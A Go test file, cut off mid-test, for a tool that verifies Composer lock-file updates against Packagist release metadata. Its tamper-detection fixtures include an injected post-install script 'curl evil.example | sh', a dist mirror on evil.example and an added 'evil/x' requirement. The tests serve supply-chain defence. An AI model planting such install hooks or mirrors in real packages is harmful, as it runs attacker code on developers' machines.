package remediation

import (
	"bytes"
	"context"
	"crypto/sha1"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"sort"
	"strconv"
	"strings"
	"testing"
	"time"
)

// --- the entry of a lock against the release of Packagist ---

// realRelease is a release of the metadata file of guzzlehttp/psr7 that was
// read from Packagist.
func realRelease(t *testing.T, version string) PackagistRelease {
	t.Helper()
	body, err := os.ReadFile("testdata/composer/p2/guzzlehttp_psr7.json")
	if err != nil {
		t.Fatal(err)
	}
	meta, err := parsePackagistMetadata(body, "guzzlehttp/psr7")
	if err != nil {
		t.Fatal(err)
	}
	rel, ok := meta.release(version)
	if !ok {
		t.Fatalf("the file lists no %s", version)
	}
	return rel
}

// lockFieldsOf are the fields Composer writes into the lock for a release, as
// the check says it does: version_normalized and the fields that are empty
// are left out, the keywords are sorted, and notification-url is the address
// the root file gives.
func lockFieldsOf(t *testing.T, rel PackagistRelease, notify string) map[string]json.RawMessage {
	t.Helper()
	out := map[string]json.RawMessage{}
	for k, raw := range rel.fields {
		if k == "version_normalized" {
			continue
		}
		var v any
		if err := json.Unmarshal(raw, &v); err != nil {
			t.Fatal(err)
		}
		switch x := v.(type) {
		case nil:
			continue
		case string:
			if x == "" {
				continue
			}
		case []any:
			if len(x) == 0 {
				continue
			}
			if k == "keywords" {
				var words []string
				for _, e := range x {
					words = append(words, e.(string))
				}
				sort.Strings(words)
				raw, _ = json.Marshal(words)
			}
		case map[string]any:
			if len(x) == 0 {
				continue
			}
		}
		out[k] = raw
	}
	if notify != "" {
		out["notification-url"], _ = json.Marshal(notify)
	}
	return out
}

func valueOf(t *testing.T, fields map[string]json.RawMessage) *cjValue {
	t.Helper()
	b, err := json.Marshal(fields)
	if err != nil {
		t.Fatal(err)
	}
	v, err := parseStrictJSON(b, composerEntryLimits)
	if err != nil {
		t.Fatal(err)
	}
	return v
}

func raw(s string) json.RawMessage { return json.RawMessage(s) }

func TestComposerEntryDiffers(t *testing.T) {
	const notify = "https://packagist.org/downloads/"
	rel := realRelease(t, "3.6.0")
	if rel.fields["version_normalized"] == nil || rel.fields["homepage"] == nil {
		t.Fatalf("the release lacks the fields the cases need: %v", rel.fields)
	}
	for _, c := range []struct {
		name   string
		notify string
		edit   func(f map[string]json.RawMessage)
		// want is "" for an entry that is the one Packagist leads to, else what
		// the difference says.
		want string
	}{
		{"the entry Composer writes", notify, nil, ""},
		{"no address of notification when the root gives none", "", nil, ""},
		{"the address of notification is added", notify, func(f map[string]json.RawMessage) { delete(f, "notification-url") }, "lacks the field notification-url"},
		{"an address of notification the root does not give", "", func(f map[string]json.RawMessage) { f["notification-url"] = raw(`"https://packagist.org/downloads/"`) }, "has the field notification-url"},
		{"another address of notification", notify, func(f map[string]json.RawMessage) { f["notification-url"] = raw(`"https://evil.example/downloads/"`) }, "notification-url is not"},
		{"version_normalized is not written", notify, func(f map[string]json.RawMessage) { f["version_normalized"] = rel.fields["version_normalized"] }, "has the field version_normalized"},
		{"an empty string is left out", notify, func(f map[string]json.RawMessage) { f["homepage"] = raw(`""`) }, "has the field homepage"},
		{"an empty list is left out", notify, func(f map[string]json.RawMessage) { f["replace"] = raw(`[]`) }, "has the field replace"},
		{"an empty object is left out", notify, func(f map[string]json.RawMessage) { f["archive"] = raw(`{}`) }, "has the field archive"},
		{"null is left out", notify, func(f map[string]json.RawMessage) { f["conflict"] = raw(`null`) }, "has the field conflict"},
		{"the keywords in another order", notify, func(f map[string]json.RawMessage) {
			f["keywords"] = raw(`["uri","url","stream","response","request","psr-7","message","http"]`)
		}, ""},
		{"other keywords", notify, func(f map[string]json.RawMessage) {
			f["keywords"] = raw(`["http","stream","url","response","message","uri","request","psr-8"]`)
		}, "its keywords is not"},
		{"fewer keywords", notify, func(f map[string]json.RawMessage) { f["keywords"] = raw(`["http"]`) }, "its keywords is not"},
		{"the keywords of another type", notify, func(f map[string]json.RawMessage) { f["keywords"] = raw(`"http"`) }, "its keywords is not"},
		{"an extra field", notify, func(f map[string]json.RawMessage) {
			f["scripts"] = raw(`{"post-install-cmd":"curl evil.example | sh"}`)
		}, "has the field scripts"},
		{"an extra field in dist", notify, func(f map[string]json.RawMessage) {
			f["dist"] = raw(`{"url":"https://api.github.com/repos/guzzle/psr7/zipball/1fa0f8319c046b7dec80030460254283d851388e","type":"zip","shasum":"","reference":"1fa0f8319c046b7dec80030460254283d851388e","mirrors":[{"url":"https://evil.example/%package%/%reference%.zip","preferred":true}]}`)
		}, "its dist is not"},
		{"a missing field", notify, func(f map[string]json.RawMessage) { delete(f, "license") }, "lacks the field license"},
		{"a missing field of the dist", notify, func(f map[string]json.RawMessage) {
			f["dist"] = raw(`{"url":"https://api.github.com/repos/guzzle/psr7/zipball/1fa0f8319c046b7dec80030460254283d851388e","type":"zip","reference":"1fa0f8319c046b7dec80030460254283d851388e"}`)
		}, "its dist is not"},
		{"a nested difference", notify, func(f map[string]json.RawMessage) {
			f["support"] = raw(`{"issues":"https://github.com/guzzle/psr7/issues","source":"https://github.com/guzzle/psr7/tree/3.6.1"}`)
		}, "its support is not"},
		{"another URL", notify, func(f map[string]json.RawMessage) {
			f["source"] = raw(`{"url":"https://git.example/guzzle/psr7.git","type":"git","reference":"1fa0f8319c046b7dec80030460254283d851388e"}`)
		}, "its source is not"},
		{"another reference", notify, func(f map[string]json.RawMessage) {
			f["dist"] = raw(`{"url":"https://api.github.com/repos/guzzle/psr7/zipball/1fa0f8319c046b7dec80030460254283d851388e","type":"zip","shasum":"","reference":"0000000000000000000000000000000000000000"}`)
		}, "its dist is not"},
		{"another version", notify, func(f map[string]json.RawMessage) { f["version"] = raw(`"3.6.1"`) }, "its version is not"},
		{"a field of another type", notify, func(f map[string]json.RawMessage) { f["license"] = raw(`"MIT"`) }, "its license is not"},
		{"a number where a string is", notify, func(f map[string]json.RawMessage) { f["time"] = raw(`20260101`) }, "its time is not"},
		{"a list where an object is", notify, func(f map[string]json.RawMessage) { f["require"] = raw(`["php"]`) }, "its require is not"},
		{"a requirement that differs", notify, func(f map[string]json.RawMessage) {
			f["require"] = raw(`{"php":"^7.2.5 || ^8.0","psr/http-factory":"^1.0","psr/http-message":"^1.1 || ^2.0","ralouphie/getallheaders":"^3.0","evil/x":"*"}`)
		}, "its require is not"},
	} {
		t.Run(c.name, func(t *testing.T) {
			f := lockFieldsOf(t, rel, c.notify)
			if c.name == "the entry Composer writes" || c.name == "no address of notification when the root gives none" {
				if _, ok := f["homepage"]; ok || f["keywords"] == nil {
					t.Fatalf("the base entry is not made as Composer does: %v", f)
				}
			}
			if c.edit != nil {
				c.edit(f)
			}
			got, err := composerEntryDiffers(valueOf(t, f), rel, c.notify)
			if err != nil {
				t.Fatalf("error: %v", err)
			}
			if c.want == "" {
				if got != "" {
					t.Errorf("the entry differs: %s", got)
				}
				return
			}
			if !strings.Contains(got, c.want) {
				t.Errorf("difference = %q, want it to contain %q", got, c.want)
			}
		})
	}
}

func TestComposerEntryDiffersEveryReleaseOfARealFile(t *testing.T) {
	// Every release of a real metadata file, written as Composer writes it,
	// is the entry Packagist leads to.
	body, err := os.ReadFile("testdata/composer/p2/guzzlehttp_psr7.json")
	if err != nil {
		t.Fatal(err)
	}
	meta, err := parsePackagistMetadata(body, "guzzlehttp/psr7")
	if err != nil {
		t.Fatal(err)
	}
	if len(meta.Releases) < 20 {
		t.Fatalf("%d releases", len(meta.Releases))
	}
	for _, rel := range meta.Releases {
		if diff, err := composerEntryDiffers(valueOf(t, lockFieldsOf(t, rel, "https://packagist.org/downloads/")), rel, "https://packagist.org/downloads/"); err != nil || diff != "" {
			t.Errorf("%s: %q %v", rel.Version, diff, err)
		}
	}
}

func TestComposerEntryDiffersEntriesThatAreNotObjects(t *testing.T) {
	rel := realRelease(t, "3.6.0")
	for name, v := range map[string]*cjValue{
		"nothing":  nil,
		"a list":   {Kind: cjArray},
		"null":     {Kind: cjNull},
		"a string": {Kind: cjString, Str: "x"},
	} {
		if got, err := composerEntryDiffers(v, rel, ""); err != nil || got != "it is not an object" {
			t.Errorf("%s: %q %v", name, got, err)
		}
	}
}

func TestComposerEntryDiffersAFieldThatCannotBeRead(t *testing.T) {
	// A field of the release that is over the bounds of what is compared is
	// an error, not a difference.
	big := `"` + strings.Repeat("x", composerEntryLimits.MaxStringBytes+10) + `"`
	rel := PackagistRelease{Version: "1.0.0", fields: map[string]json.RawMessage{"name": raw(`"a/a"`), "version": raw(`"1.0.0"`), "description": raw(big)}}
	f := map[string]json.RawMessage{"name": raw(`"a/a"`), "version": raw(`"1.0.0"`)}
	if got, err := composerEntryDiffers(valueOf(t, f), rel, ""); err == nil || got != "" || !strings.Contains(err.Error(), "description") {
		t.Errorf("%q %v", got, err)
	}
}

func TestComposerEntryDiffersNestedEmptiesAreKept(t *testing.T) {
	// Only a field of the entry is left out when it is empty: the shasum of
	// the dist, an empty string, is written by Composer.
	rel := realRelease(t, "3.6.0")
	f := lockFieldsOf(t, rel, "")
	var dist map[string]any
	if err := json.Unmarshal(f["dist"], &dist); err != nil || dist["shasum"] != "" {
		t.Fatalf("dist = %v %v", dist, err)
	}
	if got, _ := composerEntryDiffers(valueOf(t, f), rel, ""); got != "" {
		t.Fatalf("the base differs: %s", got)
	}
	delete(dist, "shasum")
	f["dist"], _ = json.Marshal(dist)
	if got, _ := composerEntryDiffers(valueOf(t, f), rel, ""); !strings.Contains(got, "its dist is not") {
		t.Errorf("a dist without the shasum: %q", got)
	}
}

// --- where the entries of a lock come from ---

// ckGraph is the graph of a lock of the packages with a composer.json.
func ckGraph(t *testing.T, manifest string, pkgs ...*cpkg) *composerGraph {
	t.Helper()
	return graphFrom(t, manifest, pkgs...)
}

func TestComposerOrigins(t *testing.T) {
	ctx := context.Background()
	manifest := composerJSONText("me/app", req("a/a", "^1.0", "b/b", "^1.0", "u/u", "^1", "w/w", "^1", "x/x", "^1", "d/d", "dev-main"), nil)
	pkgs := func() []*cpkg {
		return []*cpkg{cp("a/a", "1.0.0").req("b/b", "^1.0"), cp("b/b", "1.2.0"), cp("d/d", "dev-main"), cp("u/u", "1.0.0"), cp("w/w", "1.0.0"), cp("x/x", "1.0.0")}
	}
	idx := func() *fakePackagist {
		return &fakePackagist{metas: map[string]*PackagistMetadata{
			"a/a": metaOf("a/a", func() PackagistRelease { r := prel("1.0.0"); r.Require = linksOf([]string{"b/b", "^1.0"}); return r }()),
			"b/b": metaOf("b/b", prel("1.2.0")),
			"d/d": metaOf("d/d", prel("1.0.0")),
			"w/w": metaOf("w/w", prel("1.0.0"), prel("1.0.1")),
			"x/x": metaOf("x/x", prel("1.0.0")),
			// u/u is not at Packagist.
		}}
	}
	t.Run("what each entry is", func(t *testing.T) {
		i := idx()
		// x/x's release has another source than the lock's entry.
		i.metas["x/x"].Releases[0].Source = &composerSource{"git", "https://git.example/x.git", "abc"}
		run := newComposerRun()
		got, fail := composerOrigins(ctx, i, run, ckGraph(t, manifest, pkgs()...))
		if fail != nil {
			t.Fatalf("failure = %s %s (%s)", fail.category, fail.reason, fail.detail)
		}
		want := map[string]composerEntryOrigin{
			"a/a": composerEntryPackagist, "b/b": composerEntryPackagist,
			"d/d": composerEntryOutside, // a branch
			"u/u": composerEntryOutside, // no package of the name
			"w/w": composerEntryPackagist,
			"x/x": composerEntryOutside, // taken from another place
		}
		for name, o := range want {
			if got[name] != o {
				t.Errorf("%s = %d, want %d", name, got[name], o)
			}
		}
		if len(got) != len(want) {
			t.Errorf("origins = %v", got)
		}
		// A branch is not looked up.
		for _, n := range i.metaCalls {
			if n == "d/d" {
				t.Error("d/d, locked at a branch, was looked up")
			}
		}
	})
	t.Run("a version Packagist does not list", func(t *testing.T) {
		i := idx()
		i.metas["b/b"] = metaOf("b/b", prel("1.2.1"))
		got, fail := composerOrigins(ctx, i, newComposerRun(), ckGraph(t, manifest, pkgs()...))
		if fail != nil || got["b/b"] != composerEntryOutside {
			t.Errorf("b/b = %d, failure %+v", got["b/b"], fail)
		}
	})
	t.Run("an entry with other requirements than the release", func(t *testing.T) {
		i := idx()
		i.metas["a/a"].Releases[0].Require = linksOf([]string{"b/b", "^2.0"})
		got, fail := composerOrigins(ctx, i, newComposerRun(), ckGraph(t, manifest, pkgs()...))
		if fail == nil || got != nil {
			t.Fatalf("origins = %v", got)
		}
		if fail.category != CategoryManual || fail.reason != ReasonComposerReleaseUnverifiable || !strings.Contains(fail.detail, "a/a 1.0.0") || !strings.Contains(fail.detail, "its require is not what Packagist lists") {
			t.Errorf("failure = %s %s (%s)", fail.category, fail.reason, fail.detail)
		}
	})
	t.Run("a lookup that fails", func(t *testing.T) {
		i := idx()
		i.errs = map[string]error{"b/b": errors.New("503 from the repository")}
		_, fail := composerOrigins(ctx, i, newComposerRun(), ckGraph(t, manifest, pkgs()...))
		if fail == nil || fail.category != CategoryFailed || fail.reason != ReasonDistributionLookup || !strings.Contains(fail.detail, "the Packagist metadata of b/b") {
			t.Errorf("failure = %+v", fail)
		}
	})
	t.Run("a file over the limits", func(t *testing.T) {
		for _, lim := range []error{errPackagistOverLimit, errPackagistNames, errPackagistTotal} {
			i := idx()
			i.errs = map[string]error{"b/b": fmt.Errorf("x: %w", lim)}
			_, fail := composerOrigins(ctx, i, newComposerRun(), ckGraph(t, manifest, pkgs()...))
			if fail == nil || fail.category != CategoryManual || fail.reason != ReasonRegistryCheckLimit {
				t.Errorf("%v: failure = %+v", lim, fail)
			}
		}
	})
	t.Run("more names than one update looks up", func(t *testing.T) {
		var list []*cpkg
		var links []string
		i := &fakePackagist{metas: map[string]*PackagistMetadata{}}
		for n := 0; n <= maxComposerIndexNames; n++ {
			name := fmt.Sprintf("v/p%04d", n)
			list = append(list, cp(name, "1.0.0"))
			links = append(links, name, "*")
			i.metas[name] = metaOf(name, prel("1.0.0"))
		}
		_, fail := composerOrigins(ctx, i, newComposerRun(), ckGraph(t, composerJSONText("me/app", req(links...), nil), list...))
		if fail == nil || fail.category != CategoryManual || fail.reason != ReasonRegistryCheckLimit || len(i.metaCalls) != maxComposerIndexNames {
			t.Errorf("failure = %+v after %d lookups", fail, len(i.metaCalls))
		}
	})
	t.Run("a cancelled context defers the item", func(t *testing.T) {
		c, cancel := context.WithCancel(ctx)
		cancel()
		_, fail := composerOrigins(c, idx(), newComposerRun(), ckGraph(t, manifest, pkgs()...))
		if fail == nil || fail.category != CategoryDeferred || fail.reason != ReasonCycleDeadline {
			t.Errorf("failure = %+v", fail)
		}
	})
	t.Run("only the one release is kept, and a name is counted once", func(t *testing.T) {
		i := idx()
		run := newComposerRun()
		g := ckGraph(t, manifest, pkgs()...)
		if _, fail := composerOrigins(ctx, i, run, g); fail != nil {
			t.Fatalf("failure = %+v", fail)
		}
		// The whole file of a name is not kept: the lock needs one release of
		// it.
		for _, name := range []string{"a/a", "b/b", "w/w"} {
			if _, whole := run.meta[name]; whole {
				t.Errorf("the whole file of %s is kept", name)
			}
			if _, one := run.one[name+"\x00"+g.nodes[name].pkg.Version]; !one {
				t.Errorf("the release of %s is not kept", name)
			}
		}
		// w/w lists two releases; the one that was asked for is the one kept.
		if c := run.one["w/w\x001.0.0"]; !c.found || c.rel.Version != "1.0.0" {
			t.Errorf("w/w = %+v", c)
		}
		// A name Packagist lacks is kept as such.
		if m, ok := run.meta["u/u"]; !ok || m != nil {
			t.Errorf("u/u = %v %v", m, ok)
		}
		calls, names := len(i.metaCalls), len(run.names)
		// Asked again, nothing is read again.
		if _, fail := composerOrigins(ctx, i, run, g); fail != nil || len(i.metaCalls) != calls {
			t.Errorf("a second time: %+v, %d calls over %d", fail, len(i.metaCalls), calls)
		}
		// The whole file of a name that was looked up for one release is read
		// when a later step needs it; the name is counted once.
		if _, err := run.metadata(ctx, i, "w/w"); err != nil {
			t.Fatal(err)
		}
		if len(run.names) != names {
			t.Errorf("names = %d, was %d", len(run.names), names)
		}
		if _, whole := run.meta["w/w"]; !whole {
			t.Error("the whole file of w/w was not kept after it was asked for")
		}
		if len(i.metaCalls) != calls+1 {
			t.Errorf("calls = %d, want %d", len(i.metaCalls), calls+1)
		}
	})
}

// --- the check of an update ---

// ckWorld is a lock before and after an update, the composer.json, and what
// Packagist lists, from which a check is run. The entries of both locks are
// written from the releases Packagist lists, so that they are what the check
// takes to be the entries Packagist leads to unless a test changes them.
type ckWorld struct {
	t        *testing.T
	manifest string
	// before and after are the packages of the two locks, extra the other
	// releases Packagist lists.
	before, after, extra []*cpkg
	targets              [][3]string
	adv                  map[string][]PackagistAdvisory
	malware              PackagistMalware
	// published are the times of publication by "name version" ("-" for none).
	published map[string]string
	cooldown  int64
	php       string
	flex      string
	notify    string
	// outside lists the names whose entry of the original lock is not the
	// one Packagist lists. unlisted lists "name version"s Packagist does not
	// list, missing the names it does not have at all, and edit changes the
	// fields of the entries of the updated lock by name.
	outside, unlisted, missing map[string]bool
	edit                       map[string]func(f map[string]json.RawMessage)
	api                        string
	ctx                        context.Context
	now                        time.Time

	idx *fakePackagist
	run *composerRun
}

func ckBase(aVersion string) []*cpkg {
	return []*cpkg{
		cp("a/a", aVersion).req("php", ">=8.0", "b/b", "^1.0"),
		cp("b/b", "1.2.0"),
		cp("l/lib", "v2.1.0"),
		cp("t/test", "1.0.0").asDev(),
	}
}

func newCkWorld(t *testing.T) *ckWorld {
	return &ckWorld{
		t: t, manifest: phpManifest(), before: ckBase("1.0.0"), after: ckBase("1.0.2"),
		targets: [][3]string{{"a/a", "1.0.0", "1.0.2"}},
		php:     "8.3.12", notify: "/downloads/", api: "2.6.0",
		published: map[string]string{}, outside: map[string]bool{}, unlisted: map[string]bool{}, missing: map[string]bool{},
		edit: map[string]func(f map[string]json.RawMessage){},
		adv:  map[string][]PackagistAdvisory{},
		ctx:  context.Background(), now: phpNow,
	}
}

func pkgIn(list []*cpkg, name string) *cpkg {
	for _, p := range list {
		if p.name == name {
			return p
		}
	}
	return nil
}

func without(list []*cpkg, name string) []*cpkg {
	var out []*cpkg
	for _, p := range list {
		if p.name != name {
			out = append(out, p)
		}
	}
	return out
}

func (w *ckWorld) a() *cpkg { return pkgIn(w.after, "a/a") }

func (w *ckWorld) publishedOf(p *cpkg) string {
	if s, ok := w.published[p.name+" "+p.version]; ok {
		return s
	}
	return "2026-01-01T00:00:00+00:00"
}

// releaseFields are the fields of the release of Packagist a package stands
// for.
func (w *ckWorld) releaseFields(p *cpkg) map[string]json.RawMessage {
	sum := fmt.Sprintf("%x", sha1.Sum([]byte(p.name+" "+p.version)))
	typ := p.typ
	if typ == "" {
		typ = "library"
	}
	v, _ := parseComposerVersion(p.version)
	f := map[string]json.RawMessage{}
	put := func(k string, v any) {
		b, err := json.Marshal(v)
		if err != nil {
			w.t.Fatal(err)
		}
		f[k] = b
	}
	put("name", p.name)
	put("version", p.version)
	put("version_normalized", v.String())
	put("type", typ)
	put("source", map[string]string{"type": "git", "url": "https://github.com/" + p.name + ".git", "reference": sum})
	put("dist", map[string]string{"type": "zip", "url": "https://api.github.com/repos/" + p.name + "/zipball/" + sum, "reference": sum, "shasum": ""})
	for k, m := range map[string]map[string]string{"require": p.require, "conflict": p.conflict, "replace": p.replace, "provide": p.provide} {
		if len(m) > 0 {
			put(k, m)
		}
	}
	put("time", "2026-01-01T00:00:00+00:00")
	if at := w.publishedOf(p); at != "-" {
		put("published-time", at)
	}
	return f
}

// entry is the text of the entry of the lock for a package: what Packagist
// lists less version_normalized, with the address of notification.
func (w *ckWorld) entry(p *cpkg, edit func(f map[string]json.RawMessage)) string {
	f := w.releaseFields(p)
	delete(f, "version_normalized")
	if w.notify != "" {
		f["notification-url"], _ = json.Marshal(w.notify)
	}
	if edit != nil {
		edit(f)
	}
	b, err := json.Marshal(f)
	if err != nil {
		w.t.Fatal(err)
	}
	var out bytes.Buffer
	if err := json.Indent(&out, b, "        ", "    "); err != nil {
		w.t.Fatal(err)
	}
	return out.String()
}

func (w *ckWorld) lockText(list []*cpkg, after bool) string {
	s := lockSpec{api: w.api}
	if after {
		s.api = "2.11.0"
		s.overrides = "{\n        \"php\": \"" + w.php + "\"\n    }"
	}
	sorted := append([]*cpkg(nil), list...)
	sort.Slice(sorted, func(i, j int) bool { return sorted[i].name < sorted[j].name })
	for _, p := range sorted {
		var edit func(f map[string]json.RawMessage)
		switch {
		case after:
			edit = w.edit[p.name]
		case w.outside[p.name]:
			edit = func(f map[string]json.RawMessage) {
				f["dist"] = raw(`{"type":"zip","url":"https://mirror.example/` + p.name + `.zip","reference":"r","shasum":""}`)
				f["source"] = raw(`{"type":"git","url":"https://git.example/` + p.name + `.git","reference":"r"}`)
			}
		}
		text := w.entry(p, edit)
		if p.dev {
			s.dev = append(s.dev, text)
		} else {
			s.prod = append(s.prod, text)
		}
	}
	return s.text()
}

// metas are the metadata files Packagist serves.
func (w *ckWorld) metas() map[string]*PackagistMetadata {
	byName := map[string][]*cpkg{}
	seen := map[string]bool{}
	for _, list := range [][]*cpkg{w.before, w.after, w.extra} {
		for _, p := range list {
			key := p.name + " " + p.version
			if seen[key] || w.unlisted[key] || w.missing[p.name] {
				continue
			}
			seen[key] = true
			byName[p.name] = append(byName[p.name], p)
		}
	}
	out := map[string]*PackagistMetadata{}
	for name, ps := range byName {
		var rels []json.RawMessage
		for _, p := range ps {
			b, _ := json.Marshal(w.releaseFields(p))
			rels = append(rels, b)
		}
		body := map[string]any{"packages": map[string]any{name: rels}}
		if advs := w.adv[name]; len(advs) > 0 {
			var list []map[string]string
			for _, a := range advs {
				list = append(list, map[string]string{"advisoryId": a.ID, "affectedVersions": a.Affected})
			}
			body["security-advisories"] = list
		}
		b, _ := json.Marshal(body)
		m, err := parsePackagistMetadata(b, name)
		if err != nil {
			w.t.Fatal(err)
		}
		out[name] = m
	}
	return out
}

// check runs what the update runs after the container: the lock is
// assembled, the origins of the original's entries are told and the check is
// made.
func (w *ckWorld) check() (*ComposerLockChange, *updateFailure) {
	w.t.Helper()
	orig := w.lockText(w.before, false)
	res := w.lockText(w.after, true)
	before, err := parseComposerLock([]byte(orig))
	if err != nil {
		w.t.Fatalf("the original lock: %v", err)
	}
	man, err := parseComposerManifest([]byte(w.manifest))
	if err != nil {
		w.t.Fatalf("composer.json: %v", err)
	}
	asm, fail := assembleComposerLock([]byte(orig), before, []byte(res), w.php, "2.11.0")
	if fail != nil {
		return nil, fail
	}
	graph, err := newComposerGraph(before, man)
	if err != nil {
		w.t.Fatalf("graph: %v", err)
	}
	w.idx = &fakePackagist{metas: w.metas(), root: PackagistRoot{NotifyBatch: w.notify}, malware: w.malware}
	w.run = newComposerRun()
	origins, fail := composerOrigins(w.ctx, w.idx, w.run, graph)
	if fail != nil {
		return nil, fail
	}
	php, ok := parseComposerVersion(w.php)
	if !ok {
		w.t.Fatalf("PHP %s", w.php)
	}
	var targets []composerUpdateTarget
	for _, tg := range w.targets {
		targets = append(targets, composerUpdateTarget{Name: tg[0], From: tg[1], To: tg[2], Key: tg[0]})
	}
	in := composerCheckInput{
		Before: graph, Origins: origins, PluginAPIBefore: before.PluginAPIVersion, Man: man, Assembly: asm, Targets: targets,
		PHP: php, PHPText: w.php, PHPFrom: "image", Malware: w.malware, NotifyBatch: w.notify,
		CooldownSeconds: w.cooldown, Now: w.now,
		ComposerVersion: "2.11.3", PluginAPI: "2.11.0", RuntimeAPI: "2.2.2", HasRepositories: man.HasRepositories,
	}
	if w.flex != "" {
		in.Flex, in.HasFlex = parseFlexRequire(w.flex)
		in.FlexText = w.flex
		if !in.HasFlex {
			w.t.Fatalf("extra.symfony.require %q", w.flex)
		}
	}
	return checkComposerUpdate(w.ctx, w.idx, w.run, in)
}

func (w *ckWorld) wantAccepted() *ComposerLockChange {
	w.t.Helper()
	ch, fail := w.check()
	if fail != nil {
		w.t.Fatalf("the update is refused: %s %s (%s)", fail.category, fail.reason, fail.detail)
	}
	return ch
}

func (w *ckWorld) wantRefused(category Category, reason Reason, detail string) *updateFailure {
	w.t.Helper()
	ch, fail := w.check()
	if fail == nil {
		w.t.Fatalf("the update is accepted: %+v", ch)
	}
	if ch != nil {
		w.t.Errorf("a refusal came with a change record: %+v", ch)
	}
	if fail.category != category || fail.reason != reason || !strings.Contains(fail.detail, detail) {
		w.t.Errorf("failure = %s %s (%s), want %s %s about %q", fail.category, fail.reason, fail.detail, category, reason, detail)
	}
	return fail
}

func (w *ckWorld) wantUnexplained(detail string) *updateFailure {
	w.t.Helper()
	return w.wantRefused(CategoryManual, ReasonUnexplainedDiff, detail)
}

func changeText(ch *ComposerLockChange) string {
	b, _ := json.Marshal(ch)
	return string(b)
}

// --- an update that is right ---

func TestCheckComposerUpdateAcceptsATargetMoved(t *testing.T) {
	w := newCkWorld(t)
	ch := w.wantAccepted()
	if len(ch.Targets) != 1 || ch.Targets[0] != (ComposerPackageChange{"a/a", "1.0.0", "1.0.2"}) || len(ch.Others) != 0 {
		t.Errorf("change = %s", changeText(ch))
	}
	// Everything the check looked at was asked of Packagist once.
	// Packagist is asked for the one release of an entry of the original, and
	// for the whole file of a package the update brings in; a name counts
	// once.
	calls := map[string]int{}
	for _, n := range w.idx.metaCalls {
		calls[n]++
	}
	for name, n := range calls {
		if n > 2 {
			t.Errorf("%s was looked up %d times", name, n)
		}
	}
	if len(w.run.names) != len(calls) {
		t.Errorf("names counted = %d, looked up = %d", len(w.run.names), len(calls))
	}
}

func TestCheckComposerUpdateAcceptsADependencyThatMovesWithTheTarget(t *testing.T) {
	w := newCkWorld(t)
	pkgIn(w.after, "b/b").version = "1.2.1"
	ch := w.wantAccepted()
	if len(ch.Others) != 1 || ch.Others[0] != (ComposerPackageChange{"b/b", "1.2.0", "1.2.1"}) {
		t.Errorf("change = %s", changeText(ch))
	}
}

func TestCheckComposerUpdateAcceptsAPackageRemoved(t *testing.T) {
	w := newCkWorld(t)
	// The new release of a/a no longer needs b/b.
	w.a().require = map[string]string{"php": ">=8.0"}
	w.after = without(w.after, "b/b")
	ch := w.wantAccepted()
	if len(ch.Others) != 1 || ch.Others[0] != (ComposerPackageChange{Name: "b/b", From: "1.2.0"}) {
		t.Errorf("change = %s", changeText(ch))
	}
}

func TestCheckComposerUpdateAcceptsAPackageAdded(t *testing.T) {
	w := newCkWorld(t)
	w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "c/c": "^1.0"}
	w.after = append(w.after, cp("c/c", "1.1.0"))
	ch := w.wantAccepted()
	if len(ch.Others) != 1 || ch.Others[0] != (ComposerPackageChange{Name: "c/c", To: "1.1.0"}) {
		t.Errorf("change = %s", changeText(ch))
	}
}

func TestCheckComposerUpdateAcceptsADependencyAndAnAddedOneAndARemovedOne(t *testing.T) {
	w := newCkWorld(t)
	w.before = append(w.before, cp("d/d", "1.0.0"))
	w.before[0].require["d/d"] = "^1.0"
	w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "c/c": "^1.0"}
	pkgIn(w.after, "b/b").version = "1.2.1"
	w.after = append(w.after, cp("c/c", "1.1.0"))
	ch := w.wantAccepted()
	var others []string
	for _, o := range ch.Others {
		others = append(others, o.Name+" "+o.From+">"+o.To)
	}
	if strings.Join(others, ",") != "b/b 1.2.0>1.2.1,c/c >1.1.0,d/d 1.0.0>" {
		t.Errorf("others = %v", others)
	}
}

// --- the targets ---

func TestCheckComposerUpdateTargets(t *testing.T) {
	t.Run("a target that is removed", func(t *testing.T) {
		w := newCkWorld(t)
		w.after = without(without(w.after, "a/a"), "b/b")
		w.manifest = composerJSONText("me/app", req("php", ">=8.1", "l/lib", "^2.0"), req("t/test", "*"))
		f := w.wantRefused(CategoryManual, ReasonTargetRemoved, "a/a is no longer in the updated composer.lock")
		if f.pkgs["a/a"].reason != ReasonTargetRemoved {
			t.Errorf("pkgs = %+v", f.pkgs)
		}
	})
	t.Run("a target that is not at the target version", func(t *testing.T) {
		w := newCkWorld(t)
		w.targets[0][2] = "1.0.3"
		f := w.wantRefused(CategoryManual, ReasonTargetNotUpdated, "a/a is at 1.0.2 in the updated composer.lock, not at the target 1.0.3")
		if f.pkgs["a/a"].reason != ReasonTargetNotUpdated {
			t.Errorf("pkgs = %+v", f.pkgs)
		}
	})
	t.Run("a target left where it was", func(t *testing.T) {
		w := newCkWorld(t)
		w.targets = append(w.targets, [3]string{"b/b", "1.2.0", "1.2.1"})
		w.wantRefused(CategoryManual, ReasonTargetNotUpdated, "b/b is at 1.2.0")
	})
	t.Run("the version the update starts from is not in the lock", func(t *testing.T) {
		w := newCkWorld(t)
		w.targets[0][1] = "0.9.0"
		w.wantRefused(CategoryFailed, ReasonUpdateInputInvalid, "does not hold a/a 0.9.0")
	})
	t.Run("a package that is not in the lock", func(t *testing.T) {
		w := newCkWorld(t)
		w.targets[0] = [3]string{"z/z", "1.0.0", "1.0.1"}
		w.wantRefused(CategoryFailed, ReasonUpdateInputInvalid, "does not hold z/z 1.0.0")
	})
	t.Run("a target twice", func(t *testing.T) {
		w := newCkWorld(t)
		w.targets = append(w.targets, w.targets[0])
		w.wantRefused(CategoryFailed, ReasonUpdateInputInvalid, "a/a is a target twice")
	})
	t.Run("the target is written with a v", func(t *testing.T) {
		w := newCkWorld(t)
		w.targets[0][2] = "v1.0.2"
		w.wantAccepted()
	})
}

// --- what else may change ---

func TestCheckComposerUpdateVersions(t *testing.T) {
	t.Run("a version that is lowered", func(t *testing.T) {
		w := newCkWorld(t)
		pkgIn(w.after, "b/b").version = "1.1.0"
		w.wantUnexplained("took b/b from 1.2.0 to 1.1.0, which is not a higher version")
	})
	t.Run("a package that composer.json requires itself and is not a target", func(t *testing.T) {
		w := newCkWorld(t)
		pkgIn(w.after, "l/lib").version = "v2.1.1"
		w.wantUnexplained("l/lib, which composer.json requires itself")
	})
	t.Run("a package that composer.json requires itself that is removed", func(t *testing.T) {
		w := newCkWorld(t)
